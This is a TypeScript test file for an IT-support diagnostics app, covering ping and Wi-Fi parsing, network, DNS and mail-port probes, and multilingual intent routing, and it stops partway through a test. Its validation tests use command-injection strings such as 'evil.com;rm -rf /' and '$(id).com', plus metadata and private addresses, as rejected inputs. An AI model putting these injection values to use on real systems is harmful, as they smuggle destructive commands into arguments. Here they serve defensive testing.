import assert from 'node:assert/strict';
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { test } from 'node:test';
import { createDefaultTelemetryDeps } from '../apps/worker/src/telemetry/index.ts';
import {
  collectNetworkSignal, externalPingTarget, parseLinuxWireless, parseMacWifi, parsePingSeries, parseWindowsWifi,
} from '../apps/worker/src/telemetry/network-collector.ts';
import { collectPeripheralHealth, countLpstatJobs, parseLpstatScheduler } from '../apps/worker/src/telemetry/peripheral-collector.ts';
import { windowsPowerShell, windowsSystem32 } from '../apps/worker/src/telemetry/windows.ts';
import {
  diagnosePrinterOrAudio, diagnoseSlowInternet, isPrivateAddress, MAIL_PORTS, NETWORK_QUALITY_PATH, parseNetworkQuality, runDnsTroubleshoot,
  runInternetSpeedTest, runMailPortBottleneck, socketPortProbe, SPEED_TEST_TIMEOUT_MS, Tier1ProbeRefused, validatePublicHostname,
  type DnsResolverLike, type NetworkSummary, type PortProbe, type SpeedTestRunner,
} from '../apps/api/src/tier1-diagnostics.ts';
import { composeDns, composePeripheral, composeSlowInternet, composeSpeedTest, domainsIn, isExplanatoryAsk, planTier1 } from '../apps/api/src/tier1-ask.ts';
import { verifyCommandForMetric, verifyCommandForTier1 } from '../apps/api/src/verify-command.ts';
import { composeDeviceStatusAnswer, detectDeviceMetricFocus, type DeviceStatusView } from '../apps/api/src/device-status-intent.ts';
import { rootCauseDetailsSchema, type RootCauseDetails } from '../packages/shared/src/root-cause-telemetry.ts';
import { signAgentTelemetryEnvelope } from '../packages/shared/src/agent-envelope.ts';
import { createServer } from '../apps/api/src/app.ts';
import { EnterpriseDataStore } from '../apps/api/src/store.ts';
import { runtimeFixture } from './support/disposable-postgres.ts';
import { GeminiRuntimeOrchestrator, LocalLlmRuntimeOrchestrator, readAIRuntimeConfig, replyLanguageFor } from '../packages/connectors/src/ai-runtime.ts';
import { DeterministicMockAIOrchestrator } from '../packages/connectors/src/index.ts';
import type { AgentTelemetryReport } from '../packages/shared/src/terminal-contracts.ts';

const ok = (stdout: string) => ({ exitCode: 0, stdout, stderr: '' });

// --- 1. Endpoint collectors -------------------------------------------------------------------------------------

test('multi-ping parsing: average, jitter and loss on macOS, Linux and Windows', () => {
  const mac = ['64 bytes from 192.168.1.1: icmp_seq=0 ttl=64 time=4.0 ms', '64 bytes from 192.168.1.1: icmp_seq=1 ttl=64 time=6.0 ms',
    '64 bytes from 192.168.1.1: icmp_seq=2 ttl=64 time=5.0 ms', '64 bytes from 192.168.1.1: icmp_seq=3 ttl=64 time=9.0 ms',
    '', '--- 192.168.1.1 ping statistics ---', '5 packets transmitted, 4 packets received, 20.0% packet loss'].join('\n');
  assert.deepEqual(parsePingSeries(mac), { samplesMs: [4, 6, 5, 9], avgMs: 6, jitterMs: 2.33, lossPercent: 20 });
  const linux = '64 bytes from 1.1.1.1: icmp_seq=1 ttl=57 time=21.3 ms\n64 bytes from 1.1.1.1: icmp_seq=2 ttl=57 time=23.3 ms\n' +
    '2 packets transmitted, 2 received, 0% packet loss, time 201ms';
  assert.deepEqual(parsePingSeries(linux), { samplesMs: [21.3, 23.3], avgMs: 22.3, jitterMs: 2, lossPercent: 0 });
  const windows = 'Reply from 10.0.0.1: bytes=32 time=3ms TTL=64\r\nReply from 10.0.0.1: bytes=32 time<1ms TTL=64\r\nRequest timed out.\r\n' +
    '    Packets: Sent = 3, Received = 2, Lost = 1 (33% loss),';
  assert.deepEqual(parsePingSeries(windows), { samplesMs: [3, 1], avgMs: 2, jitterMs: 2, lossPercent: 33 });
  const macSingle = 'PING 192.168.1.1 (192.168.1.1): 56 data bytes\nRequest timeout for icmp_seq 0\n\n--- 192.168.1.1 ping statistics ---\n' +
    '5 packets transmitted, 1 packets received, 80.0% packet loss\nround-trip min/avg/max/stddev = 3.710/3.710/3.710/nan ms\n';
  const single = parsePingSeries(macSingle);
  assert.deepEqual(single, { samplesMs: [3.71], avgMs: 3.71, jitterMs: null, lossPercent: 80 });
  assert.ok(Object.values(single).every(value => !Number.isNaN(value)));
  const withReply = macSingle.replace('Request timeout for icmp_seq 0\n', '64 bytes from 192.168.1.1: icmp_seq=0 ttl=64 time=3.710 ms\n');
  assert.deepEqual(parsePingSeries(withReply), { samplesMs: [3.71], avgMs: 3.71, jitterMs: null, lossPercent: 80 });
  assert.deepEqual(parsePingSeries('ping: cannot resolve'), { samplesMs: [], avgMs: null, jitterMs: null, lossPercent: null });
});

test('Wi-Fi parsing: signal %, channel and transmit rate without network names', () => {
  const mac = ['Wi-Fi:', '      Interfaces:', '        en0:', '          Current Network Information:', '            Office-Private-SSID:',
    '              PHY Mode: 802.11ac', '              Channel: 153 (5GHz, 80MHz)', '              Signal / Noise: -45 dBm / -94 dBm',
    '              Transmit Rate: 866', '          Other Local Wi-Fi Networks:', '            Neighbour:', '              Signal / Noise: -80 dBm / -94 dBm'].join('\n');
  assert.deepEqual(parseMacWifi(mac), { signalPercent: 100, channel: 153, txRateMbps: 866 });
  assert.deepEqual(parseMacWifi(mac.replace('-45 dBm', '-70 dBm')), { signalPercent: 60, channel: 153, txRateMbps: 866 });
  assert.deepEqual(parseMacWifi('Wi-Fi: off'), { signalPercent: null, channel: null, txRateMbps: null });
  const win = ['    Name                   : Wi-Fi', '    State                  : connected', '    SSID                   : Private',
    '    Channel                : 36', '    Receive rate (Mbps)    : 702', '    Transmit rate (Mbps)   : 866.7', '    Signal                 : 85%'].join('\r\n');
  assert.deepEqual(parseWindowsWifi(win), { signalPercent: 85, channel: 36, txRateMbps: 866.7 });
  assert.equal(parseWindowsWifi(win.replace('connected', 'disconnected')).signalPercent, null);
  const linux = 'Inter-| sta-|   Quality        |   Discarded packets\n face | tus | link level noise |  nwid  crypt\n' +
    ' wlan0: 0000   56.  -54.  -256        0      0      0      0     12        0\n';
  assert.deepEqual(parseLinuxWireless(linux), { signalPercent: 80, channel: null, txRateMbps: null });
});

test('Tier 1 network probe (auto mode): bounded argument arrays, allowlisted external target, real DNS lookup', async () => {
  const calls: string[][] = [];
  const looked: string[] = [];
  const deps = createDefaultTelemetryDeps('macos', 1, {
    exists: () => false,
    execCommand: async (bin, args) => {
      calls.push([bin, ...args]);
      if (bin === '/sbin/ping') {
        const target = args.at(-1)!;
        const time = target === '1.1.1.1' ? [180, 190, 200, 210] : [4, 5, 4, 5, 4];
        return ok(time.map(ms => `64 bytes from ${target}: icmp_seq=0 ttl=64 time=${ms} ms`).join('\n') +
          `\n5 packets transmitted, ${time.length} packets received, ${time.length === 5 ? '0.0' : '20.0'}% packet loss`);
      }
      if (bin === '/sbin/route') return ok('  interface: en0\n');
      if (bin === '/usr/sbin/networksetup') return ok('Hardware Port: Wi-Fi\nDevice: en0\nEthernet Address: x\n');
      if (bin === '/usr/sbin/scutil') return ok(args[0] === '--nc' ? 'Available network connection services in the current set (*=enabled):\n* (Connected) ABC VPN' : '');
      if (bin === '/usr/sbin/system_profiler') return ok('Current Network Information:\n  X:\n    Channel: 36 (5GHz)\n    Signal / Noise: -60 dBm / -90 dBm\n    Transmit Rate: 400\n');
      return { exitCode: 1, stdout: '', stderr: '' };
    },
    dnsProbe: async host => { looked.push(host); return { reachable: true, latencyMs: 12.5 }; },
  });
  const signal = await collectNetworkSignal(deps, { rootCause: true, networkMode: 'auto', gatewayTargetOverride: '192.168.1.1', externalPingTarget: '203.0.113.9' });
  assert.deepEqual(looked, ['google.com']);
  const pings = calls.filter(call => call[0] === '/sbin/ping');
  assert.deepEqual(pings.map(call => call.slice(1)).sort(), [
    ['-n', '-c', '5', '-i', '0.2', '-t', '4', '1.1.1.1'], ['-n', '-c', '5', '-i', '0.2', '-t', '4', '192.168.1.1']]);
  assert.equal(signal.gatewayLatencyMs, 4.4);
  assert.equal(signal.gatewayPacketLossPercent, 0);
  assert.equal(signal.externalLatencyMs, 195);
  assert.equal(signal.externalPacketLossPercent, 20);
  assert.equal(signal.externalJitterMs, 10);
  assert.equal(signal.interfaceType, 'wifi');
  assert.equal(signal.wifiSignalPercent, 80);
  assert.equal(signal.wifiChannel, 36);
  assert.equal(signal.wifiTxRateMbps, 400);
  assert.equal(signal.vpnActive, true);
  assert.ok(calls.every(call => call.every(arg => !/[;&|`$]/.test(arg))), 'no shell metacharacters in any argument');
  assert.equal(externalPingTarget('8.8.8.8'), '8.8.8.8');
  assert.equal(externalPingTarget('10.0.0.1'), '1.1.1.1');
  assert.equal(externalPingTarget('1.1.1.1; rm -rf /'), '1.1.1.1');
});

test('loopback_safe / NODE_ENV=test never pings the internet or resolves a public name', async () => {
  const calls: string[][] = [];
  const looked: string[] = [];
  const deps = createDefaultTelemetryDeps('linux', 1, {
    exists: () => false,
    execCommand: async (bin, args) => { calls.push([bin, ...args]); return ok('64 bytes from 127.0.0.1: time=0.1 ms\n1 packets transmitted, 1 received, 0% packet loss'); },
    dnsProbe: async host => { looked.push(host); return { reachable: true, latencyMs: 0.2 }; },
  });
  const signal = await collectNetworkSignal(deps, { rootCause: true });
  assert.equal(process.env.NODE_ENV, 'test');
  assert.deepEqual(looked, ['localhost']);
  assert.deepEqual(calls, [['/bin/ping', '-n', '-c', '1', '-W', '2', '127.0.0.1']]);
  assert.equal(signal.externalLatencyMs, undefined);
});

test('the root-cause schema accepts the additive Tier 1 fields and older payloads, and rejects bad values', () => {
  const base: RootCauseDetails = { topCpuProcesses: null, topMemoryProcesses: null, storageSummary: null, degradedServices: null,
    networkSummary: { gatewayLatencyMs: 4, dnsLatencyMs: 9, packetLossPercent: 0, gatewayReachable: true, dnsReachable: true, interfaceType: 'wifi' } };
  assert.ok(rootCauseDetailsSchema.safeParse(base).success, 'older agents');
  const tier1 = { ...base, printerSummary: { spoolerRunning: true, queuedJobs: 2 },
    networkSummary: { ...base.networkSummary!, gatewayJitterMs: 1.2, externalLatencyMs: 30, externalJitterMs: 2, externalPacketLossPercent: 0,
      wifiSignalPercent: 80, wifiChannel: 36, wifiTxRateMbps: 866, vpnActive: false } };
  assert.ok(rootCauseDetailsSchema.safeParse(tier1).success);
  assert.equal(rootCauseDetailsSchema.safeParse({ ...tier1, printerSummary: { spoolerRunning: true, queuedJobs: 1, jobTitles: ['salary.xlsx'] } }).success, false);
  assert.equal(rootCauseDetailsSchema.safeParse({ ...tier1, networkSummary: { ...tier1.networkSummary, wifiSignalPercent: 140 } }).success, false);
});

test('printer spooler and audio service: states and counts only', async () => {
  assert.equal(parseLpstatScheduler('scheduler is running'), true);
  assert.equal(parseLpstatScheduler('scheduler is not running'), false);
  assert.equal(countLpstatJobs('Office_Printer-12  someone  1024  Mon 8 Dec 10:00\nOffice_Printer-13  someone  2048  Mon 8 Dec 10:01\n'), 2);
  const seen: string[][] = [];
  const mac = createDefaultTelemetryDeps('macos', 1, {
    exists: path => path === '/usr/bin/lpstat',
    execCommand: async (bin, args) => {
      seen.push([bin, ...args]);
      if (bin === '/usr/bin/lpstat') return ok(args[0] === '-r' ? 'scheduler is running' : 'HR_Printer-7  private-user  4096  Mon 8 Dec 09:59\n');
      return { exitCode: 1, stdout: '', stderr: '' }; // pgrep: coreaudiod not running
    },
  });
  const reading = await collectPeripheralHealth(mac);
  assert.deepEqual(reading, { printerSummary: { spoolerRunning: true, queuedJobs: 1 }, audioService: { name: 'coreaudiod', state: 'STOPPED' } });
  assert.doesNotMatch(JSON.stringify(reading), /private-user|HR_Printer/);
  assert.deepEqual(seen.find(call => call[0] === '/usr/bin/pgrep'), ['/usr/bin/pgrep', '-x', 'coreaudiod']);
  const win = createDefaultTelemetryDeps('windows', 1, {
    execCommand: async (bin, args) => {
      assert.equal(bin, windowsPowerShell);
      assert.doesNotMatch(args.join(' '), /DocumentName|UserName|Document\b/);
      return ok(JSON.stringify({ Spooler: 'Stopped', Audio: 'Running', Jobs: 0 }));
    },
  });
  assert.deepEqual(await collectPeripheralHealth(win), { printerSummary: { spoolerRunning: false, queuedJobs: 0 }, audioService: { name: 'Audiosrv', state: 'RUNNING' } });
  assert.ok(windowsSystem32.length > 0);
});

// --- 2. Server-side probes -----------------------------------------------------------------------------------------

const healthy: NetworkSummary = { gatewayLatencyMs: 3, dnsLatencyMs: 12, packetLossPercent: 0, gatewayReachable: true, dnsReachable: true,
  interfaceType: 'wifi', gatewayJitterMs: 1, externalLatencyMs: 25, externalJitterMs: 2, externalPacketLossPercent: 0, wifiSignalPercent: 80, vpnActive: false };
const view = (network: Partial<NetworkSummary>, extra: { cpuPercent?: number; memoryPercent?: number } = {}) => ({
  sampledAt: new Date().toISOString(), network: { ...healthy, ...network }, cpuPercent: extra.cpuPercent ?? 20, memoryPercent: extra.memoryPercent ?? 50,
  topCpuProcesses: [{ name: 'Backup Agent', cpuPercent: 97 }], topMemoryProcesses: [{ name: 'Chrome', memoryMb: 3000 }],
});

test('diagnoseSlowInternet pinpoints each root cause and correlates the same business unit', () => {
  assert.equal(diagnoseSlowInternet(view({}), []).cause, 'HEALTHY_NETWORK');
  const wifi = diagnoseSlowInternet(view({ packetLossPercent: 20, gatewayJitterMs: 25 }), [healthy]);
  assert.equal(wifi.cause, 'LOCAL_WIFI_OR_GATEWAY');
  assert.match(wifi.findings.join(), /gateway packet loss 20%/);
  assert.equal(diagnoseSlowInternet(view({ wifiSignalPercent: 20 }), []).cause, 'LOCAL_WIFI_OR_GATEWAY');
  // A router that answers only 1 of 5 pings while the internet path is clean is ICMP rate-limiting, not a fault.
  const icmp = diagnoseSlowInternet(view({ gatewayLatencyMs: 3.71, gatewayJitterMs: null, packetLossPercent: 80, externalLatencyMs: 27.9, externalPacketLossPercent: 0 }), []);
  assert.equal(icmp.cause, 'HEALTHY_NETWORK');
  assert.match(icmp.findings.join(), /ICMP rate-limited \(80% loss, external path 0% loss\)/);
  assert.doesNotMatch(icmp.findings.join(), /gateway packet loss/);
  assert.equal(diagnoseSlowInternet(view({ packetLossPercent: 80, externalPacketLossPercent: 5 }), []).cause, 'LOCAL_WIFI_OR_GATEWAY');
  assert.equal(diagnoseSlowInternet(view({ packetLossPercent: 80, gatewayReachable: false }), []).cause, 'LOCAL_WIFI_OR_GATEWAY');
  assert.equal(diagnoseSlowInternet(view({ packetLossPercent: 80, wifiSignalPercent: 20 }), []).cause, 'LOCAL_WIFI_OR_GATEWAY');
  const isp = diagnoseSlowInternet(view({ externalLatencyMs: 180, externalPacketLossPercent: 10 }), []);
  assert.equal(isp.cause, 'ISP_OR_UPSTREAM');
  assert.equal(isp.nextStep.kind, 'ESCALATE_IT');
  const dns = diagnoseSlowInternet(view({ dnsLatencyMs: 900 }), []);
  assert.equal(dns.cause, 'DNS_FAULT');
  assert.deepEqual(dns.nextStep, { kind: 'SAFE_FIX', repairId: 'repair.network.flush_dns_cache', label: 'Flush DNS cache' });
  assert.equal(diagnoseSlowInternet(view({ dnsReachable: false }), []).cause, 'DNS_FAULT');
  const vpn = diagnoseSlowInternet(view({ vpnActive: true }), []);
  assert.equal(vpn.cause, 'DEVICE_OR_VPN_BOTTLENECK');
  assert.match(vpn.findings.join(), /VPN/);
  const busy = diagnoseSlowInternet(view({}, { cpuPercent: 97 }), []);
  assert.equal(busy.cause, 'DEVICE_OR_VPN_BOTTLENECK');
  assert.match(busy.findings.join(), /Backup Agent/);
  // Step 6: two degraded peers in the same unit outrank the local verdict.
  const shared = diagnoseSlowInternet(view({ externalLatencyMs: 300 }), [healthy, { ...healthy, externalPacketLossPercent: 15 }, { ...healthy, gatewayReachable: false }]);
  assert.equal(shared.cause, 'INFRASTRUCTURE_MULTI_DEVICE');
  assert.deepEqual(shared.peers, { checked: 3, degraded: 2 });
  assert.equal(shared.nextStep.kind, 'ESCALATE_IT');
  assert.equal(diagnoseSlowInternet(view({ externalLatencyMs: 300 }), [healthy, { ...healthy, externalPacketLossPercent: 15 }]).cause, 'ISP_OR_UPSTREAM');
});

const resolver = (records: Partial<Record<'a' | 'aaaa' | 'mx' | 'txt' | 'dmarc', unknown>>, delayMs = 0): DnsResolverLike => {
  const answer = async <T>(value: unknown) => {
    if (delayMs) await new Promise(resolve => setTimeout(resolve, delayMs));
    if (value instanceof Error) throw value;
    if (value === undefined) throw Object.assign(new Error('nodata'), { code: 'ENODATA' });
    return value as T;
  };
  return {
    resolve4: () => answer(records.a), resolve6: () => answer(records.aaaa), resolveMx: () => answer(records.mx),
    resolveTxt: host => answer(host.startsWith('_dmarc.') ? records.dmarc : records.txt),
  };
};

test('runDnsTroubleshoot: A / AAAA / MX / TXT with SPF and DMARC, timed per lookup', async () => {
  let clock = 0;
  const report = await runDnsTroubleshoot('Acme-Mail.com.', {
    now: () => (clock += 7),
    resolver: resolver({ a: ['93.184.216.34'], mx: [{ exchange: 'mx2.acme-mail.com', priority: 20 }, { exchange: 'mx1.acme-mail.com', priority: 10 }],
      txt: [['v=spf1 include:_spf.acme-mail.com ', '-all'], ['google-site-verification=x']], dmarc: [['v=DMARC1; p=quarantine; rua=mailto:d@acme-mail.com']] }),
  });
  assert.equal(report.domain, 'acme-mail.com');
  assert.deepEqual(report.a.values, ['93.184.216.34']);
  assert.equal(report.aaaa.ok, true, 'NODATA is an answer, not a failure');
  assert.deepEqual(report.mx.values.map(item => item.exchange), ['mx1.acme-mail.com', 'mx2.acme-mail.com']);
  assert.deepEqual(report.spf, { present: true, record: 'v=spf1 include:_spf.acme-mail.com -all' });
  assert.deepEqual({ present: report.dmarc.present, policy: report.dmarc.policy }, { present: true, policy: 'quarantine' });
  assert.ok(typeof report.a.ms === 'number' && report.a.ms > 0);
  assert.equal(report.verdict, 'HEALTHY');
  const noMail = await runDnsTroubleshoot('acme-web.com', { resolver: resolver({ a: ['93.184.216.34'], txt: [] }) });
  assert.equal(noMail.verdict, 'NO_MX');
  assert.equal(noMail.spf.present, false);
  assert.equal(noMail.dmarc.present, false);
  const failing = await runDnsTroubleshoot('acme-down.com', { resolver: resolver({ a: Object.assign(new Error('x'), { code: 'ESERVFAIL' }),
    aaaa: Object.assign(new Error('x'), { code: 'ESERVFAIL' }), mx: Object.assign(new Error('x'), { code: 'ESERVFAIL' }), txt: Object.assign(new Error('x'), { code: 'ESERVFAIL' }) }) });
  assert.equal(failing.verdict, 'LOOKUP_FAILED');
  assert.equal(failing.a.error, 'ESERVFAIL');
});

test('DNS / mail probes validate hostnames and refuse to leave the machine under NODE_ENV=test', async () => {
  for (const bad of ['127.0.0.1', '169.254.169.254', 'localhost', 'printer.local', 'metadata.google.internal', 'db.corp', 'a.example',
    'evil.com;rm -rf /', '$(id).com', '-x.com', 'com', 'host_name.com', 'x'.repeat(64) + '.com', '::1']) {
    assert.equal(validatePublicHostname(bad), null, bad);
    await assert.rejects(runDnsTroubleshoot(bad, { resolver: resolver({}) }), /INVALID_HOSTNAME/, bad);
  }
  assert.equal(validatePublicHostname('Mail.Example-Corp.co.uk'), 'mail.example-corp.co.uk');
  await assert.rejects(runDnsTroubleshoot('acme-mail.com'), /OFFLINE_TEST_MODE/);
  await assert.rejects(runMailPortBottleneck('acme-mail.com'), /OFFLINE_TEST_MODE/);
});

const fakeProbe = (plan: Record<number, { tcpMs: number | null; tlsMs?: number | null; bannerMs?: number | null; bannerOk?: boolean }>): PortProbe =>
  async target => ({ tlsMs: null, bannerMs: null, bannerOk: true, error: null, ...plan[target.port] } as Awaited<ReturnType<PortProbe>>);

test('runMailPortBottleneck: allowlisted ports only, public addresses only, TCP / TLS / banner verdicts', async () => {
  const lookup = async () => ['93.184.216.34'];
  for (const ports of [[22], [80], [443], [25, 3389], [0], []]) {
    await assert.rejects(runMailPortBottleneck('mx1.acme-mail.com', ports, { probe: fakeProbe({}), lookup }), /PORT_NOT_ALLOWED/, String(ports));
  }
  for (const [host, addresses] of [['mx1.acme-mail.com', ['10.0.0.5']], ['mx1.acme-mail.com', ['93.184.216.34', '192.168.1.10']],
    ['mx1.acme-mail.com', ['169.254.169.254']], ['mx1.acme-mail.com', ['::1']], ['mx1.acme-mail.com', ['100.64.1.1']]] as const) {
    await assert.rejects(runMailPortBottleneck(host, MAIL_PORTS, { probe: fakeProbe({}), lookup: async () => [...addresses] }), /PRIVATE_ADDRESS/, addresses.join());
  }
  await assert.rejects(runMailPortBottleneck('127.0.0.1', [587], { probe: fakeProbe({}) }), /PRIVATE_ADDRESS/);
  assert.equal(isPrivateAddress('8.8.8.8'), false);
  assert.equal(isPrivateAddress('fd00::1'), true);
  assert.equal(isPrivateAddress('::ffff:10.0.0.1'), true);
  assert.equal(isPrivateAddress('::ffff:8.8.8.8'), false);
  assert.equal(isPrivateAddress('2606:4700:4700::1111'), false);

  const targets: string[] = [];
  const recording: PortProbe = async (target, budget) => {
    targets.push(`${target.address}:${target.port}:${target.tls}:${target.expect}:${target.servername}:${budget}`);
    return { 25: { tcpMs: null, tlsMs: null, bannerMs: null, bannerOk: false, error: 'TIMEOUT' }, 465: { tcpMs: 30, tlsMs: 1800, bannerMs: 1900, bannerOk: true, error: null },
      587: { tcpMs: 31, tlsMs: null, bannerMs: 2100, bannerOk: true, error: null }, 993: { tcpMs: 29, tlsMs: 60, bannerMs: 120, bannerOk: true, error: null } }[target.port as number as 25 | 465 | 587 | 993]!;
  };
  const report = await runMailPortBottleneck('mx1.acme-mail.com', MAIL_PORTS, { probe: recording, lookup });
  assert.deepEqual(targets.sort(), ['93.184.216.34:25:false:smtp:mx1.acme-mail.com:3000', '93.184.216.34:465:true:smtp:mx1.acme-mail.com:3000',
    '93.184.216.34:587:false:smtp:mx1.acme-mail.com:3000', '93.184.216.34:993:true:imap:mx1.acme-mail.com:3000']);
  assert.deepEqual(report.ports.map(item => [item.port, item.verdict]), [[25, 'TCP_BLOCKED'], [465, 'TLS_SLOW'], [587, 'BANNER_SLOW'], [993, 'HEALTHY']]);
  assert.equal(report.bottleneck, 'MIXED');
  const healthyReport = await runMailPortBottleneck('mx1.acme-mail.com', [587, 993], { lookup,
    probe: fakeProbe({ 587: { tcpMs: 20, bannerMs: 60 }, 993: { tcpMs: 20, tlsMs: 40, bannerMs: 90 } }) });
  assert.equal(healthyReport.bottleneck, 'HEALTHY');
  const blocked = await runMailPortBottleneck('mx1.acme-mail.com', [587], { lookup, probe: fakeProbe({ 587: { tcpMs: null } }) });
  assert.equal(blocked.bottleneck, 'TCP_BLOCKED');
});

test('socketPortProbe measures TCP connect and greeting time against a loopback server (offline)', async t => {
  const greet = (banner: string, delay = 0) => net.createServer(socket => { setTimeout(() => socket.end(banner), delay); });
  const listen = async (server: net.Server) => { await new Promise<void>(resolve => server.listen(0, '127.0.0.1', resolve)); t.after(() => server.close()); return (server.address() as net.AddressInfo).port; };
  const smtp = await listen(greet('220 mail.test ESMTP ready\r\n', 20));
  const good = await socketPortProbe({ address: '127.0.0.1', servername: 'mail.test', port: smtp as 587, tls: false, expect: 'smtp' }, 3000);
  assert.equal(good.error, null);
  assert.equal(good.bannerOk, true);
  assert.ok(good.tcpMs !== null && good.bannerMs !== null && good.bannerMs >= good.tcpMs);
  const wrong = await listen(greet('SSH-2.0-OpenSSH\r\n'));
  const invalid = await socketPortProbe({ address: '127.0.0.1', servername: 'mail.test', port: wrong as 587, tls: false, expect: 'smtp' }, 3000);
  assert.equal(invalid.bannerOk, false);
  assert.equal(invalid.error, 'BANNER_INVALID');
  const silent = await listen(net.createServer(() => { /* never greets */ }));
  const slow = await socketPortProbe({ address: '127.0.0.1', servername: 'mail.test', port: silent as 993, tls: false, expect: 'imap' }, 150);
  assert.equal(slow.error, 'TIMEOUT');
  assert.ok(slow.tcpMs !== null);
  assert.equal(slow.bannerMs, null);
});

test('diagnosePrinterOrAudio points at the existing safe repairs', () => {
  const stopped = diagnosePrinterOrAudio({ printerSummary: { spoolerRunning: false, queuedJobs: null }, degradedServices: null }, 'printer');
  assert.equal(stopped.verdict, 'SPOOLER_STOPPED');
  assert.deepEqual(stopped.nextStep, { kind: 'SAFE_FIX', repairId: 'repair.printer.restart_spooler', label: 'Restart an idle print spooler' });
  assert.equal(diagnosePrinterOrAudio({ printerSummary: { spoolerRunning: true, queuedJobs: 4 }, degradedServices: null }, 'printer').verdict, 'QUEUE_STUCK');
  assert.equal(diagnosePrinterOrAudio({ printerSummary: { spoolerRunning: true, queuedJobs: 0 }, degradedServices: null }, 'printer').verdict, 'PRINTER_SERVICE_HEALTHY');
  const audio = diagnosePrinterOrAudio({ printerSummary: null, degradedServices: [{ name: 'coreaudiod', state: 'STOPPED' }] }, 'audio');
  assert.equal(audio.verdict, 'AUDIO_SERVICE_FAILED');
  assert.equal(audio.nextStep.kind === 'SAFE_FIX' && audio.nextStep.repairId, 'repair.audio.reset_service');
  assert.equal(diagnosePrinterOrAudio({ printerSummary: null, degradedServices: [] }, 'audio').verdict, 'AUDIO_SERVICE_HEALTHY');
  assert.equal(diagnosePrinterOrAudio(null, 'printer').verdict, 'NO_READING');
});

test('planTier1 routes English, Bangla and Banglish problems to the right probe', () => {
  const topic = (message: string, history: string[] = [], env: NodeJS.ProcessEnv = {}) => planTier1(message, history, env)?.topic ?? null;
  for (const message of ['Why is my internet so slow?', 'wifi bar bar disconnect hocche', 'amar net khub slow keno', 'ইন্টারনেট খুব ধীর কেন?']) {
    assert.equal(topic(message), 'network', message);
  }
  assert.deepEqual(planTier1('DNS problem with acme-mail.com', [], {}), { topic: 'dns', domain: 'acme-mail.com', mailHost: null });
  assert.deepEqual(planTier1('Email not sending to someone@acme-mail.com', [], {}), { topic: 'email', domain: 'acme-mail.com', mailHost: null });
  assert.deepEqual(planTier1('Outlook stuck in outbox, smtp.acme-mail.com port 587', [], {}), { topic: 'email', domain: 'acme-mail.com', mailHost: 'smtp.acme-mail.com' });
  assert.deepEqual(planTier1('Outlook mail jacche na', [], {}), { topic: 'outlook', domain: null, mailHost: null, otherwise: null }, 'Outlook trouble checks Outlook\'s own servers');
  assert.deepEqual(planTier1('amar mail jacche na', [], {}), { topic: 'outlook', domain: null, mailHost: null, otherwise: null, anyMail: true }, 'without Outlook accounts, a domain or a corporate mail host: the model helps');
  assert.deepEqual(planTier1('amar mail jacche na', [], { AIIT_CORPORATE_MAIL_DOMAIN: 'acme-mail.com' })?.otherwise, { topic: 'email', domain: 'acme-mail.com', mailHost: null });
  assert.equal(topic('My printer is not printing'), 'printer');
  assert.equal(topic('প্রিন্ট হচ্ছে না'), 'printer');
  assert.equal(topic('No sound from my speakers'), 'audio');
  assert.equal(topic('laptop e kono shobdo ashe na'), 'audio');
  assert.equal(topic('still the same', ['wifi is slow']), 'network');
  assert.equal(topic('I forgot my Wi-Fi password'), null);
  assert.equal(topic('My Mac is slow'), null);
  assert.deepEqual(domainsIn('see report.pdf and acme-mail.com, ping 10.0.0.1 or localhost'), ['acme-mail.com']);
});

// --- Bug B: a specific reading shows only that signal's alerts -----------------------------------------------------

test('Bug B: "ping koto?" shows only network alerts, never disk or memory alerts', () => {
  const device: DeviceStatusView = {
    displayName: 'Office Mac', status: 'ACTIONABLE', healthPosture: 'UNHEALTHY', connectivity: 'ONLINE', lastObservedAt: null,
    metrics: { network: { gatewayReachable: true, gatewayLatencyMs: 4.2, dnsReachable: true, dnsLatencyMs: 11.5, gatewayJitterMs: 1.1,
      packetLossPercent: 0, externalLatencyMs: 38, wifiSignalPercent: 80, vpnActive: false } } as DeviceStatusView['metrics'],
    openIncidents: [{ title: 'Low disk space', summary: 'Disk 93.7% full', severity: 'HIGH', signal: 'storage' },
      { title: 'Memory pressure', summary: 'Memory 91.6%', severity: 'MEDIUM', signal: 'memory' }],
  };
  const ping = composeDeviceStatusAnswer('Amar device er ping koto?', [device], 'network');
  assert.match(ping.answer, /Network: gateway 4\.2 ms · DNS 11\.5 ms · jitter 1\.1 ms · loss 0% · internet 38 ms · Wi-Fi 80%/);
  assert.doesNotMatch(ping.answer, /disk|memory|IT Support request/i);
  const withNetworkAlert = composeDeviceStatusAnswer('ping koto?', [{ ...device, openIncidents: [...device.openIncidents,
    { title: 'Network trouble', summary: 'Gateway timeouts', severity: 'MEDIUM', signal: 'network' }] }], 'network');
  assert.match(withNetworkAlert.answer, /Network trouble/);
  assert.doesNotMatch(withNetworkAlert.answer, /Low disk space|Memory pressure/);
  const all = composeDeviceStatusAnswer('Check my device status', [device], 'all');
  assert.match(all.answer, /Low disk space/);
  assert.match(all.answer, /Memory pressure/);
});

// --- Local 3B: Banglish in, clear English (or Bangla script) out -------------------------------------------------

test('a local model answers romanized Bangla in English, or Bangla script for a Bangla UI; Gemini keeps Banglish', async () => {
  assert.equal(replyLanguageFor('local-llm-runtime', 'banglish'), 'en');
  assert.equal(replyLanguageFor('local-llm-runtime', 'banglish', 'bn'), 'bn');
  assert.equal(replyLanguageFor('local-llm-runtime', 'bn'), 'bn');
  assert.equal(replyLanguageFor('gemini-runtime', 'banglish'), 'banglish');
  const sent: string[] = [];
  const advisory = { category: 'outlook-configuration', severity: 'LOW', disposition: 'READ_ONLY_CHECKS', language: 'en',
    answer: 'Outlook may be offline. Check that Work Offline is turned off.', confirmedFacts: [], hypotheses: [], clarifyingQuestion: null,
    readOnlyChecks: [], citedEvidence: [], confidence: 0.7 };
  const local = new LocalLlmRuntimeOrchestrator(readAIRuntimeConfig({ AIIT_AI_PROVIDER: 'local-with-fallback' }), new DeterministicMockAIOrchestrator(), {
    fetch: (async (_url: unknown, init?: { body?: unknown }) => {
      sent.push(String(init?.body ?? ''));
      return Response.json({ model: 'qwen2.5:3b', done: true, message: { role: 'assistant', content: JSON.stringify(advisory) } });
    }) as unknown as typeof fetch, sleep: async () => {},
  });
  const request = { requestId: 'r-banglish', sbuCode: 'SBU-TECH', message: 'amar outlook e mail ashche na keno', history: [], evidence: [] };
  const english = await local.converse(request);
  assert.equal(english.runtime.provider, 'local-llm-runtime', JSON.stringify(english.runtime));
  assert.match(sent.join('\n'), /detectedLanguage\\?":\\?"en\\?"/);
